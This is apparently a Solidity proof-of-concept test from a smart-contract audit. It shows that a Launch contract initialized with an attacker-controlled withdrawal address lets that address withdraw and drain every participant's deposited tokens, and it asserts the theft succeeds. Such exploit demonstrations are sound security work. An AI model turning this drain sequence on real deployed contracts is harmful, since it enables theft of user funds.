// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L07b2b3_r4 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    Launch internal badLaunch;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // relies on the (mis)configured initial withdrawal address at initialize

        _attacker(attacker);
        _victim(user1);
        _protocol(address(badLaunch));
        _measureToken(address(currency));

        // Model the claim's premise: initialize hardcodes/accepts an incorrect initial
        // withdrawal address (here: the attacker). Roles are granted at initialize and
        // WITHDRAWAL_ROLE admin is set to itself, so this can never be corrected.
        badLaunch = new Launch();
        badLaunch.initialize(attacker, testLaunchId, address(this), 18);

        _setupGroupAndParticipate();
        _finalizeAndComplete();

        uint256 amount = badLaunch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(amount, 0, "nothing withdrawable");

        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount);
        bool ok = _bypass("incorrect initial withdrawal address drains all user funds", address(badLaunch), data);
        assertTrue(ok, "bypass failed");

        assertEq(currency.balanceOf(attacker), amount, "attacker did not steal funds");
        assertEq(currency.balanceOf(address(badLaunch)), 0, "protocol drained");
    }

    function _setupGroupAndParticipate() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        badLaunch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(badLaunch), 1000 * 10 ** 18);
        badLaunch.participate(req, sig);
        vm.stopPrank();
    }

    function _finalizeAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        badLaunch.finalizeWinners(testLaunchGroupId, winners);
        badLaunch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
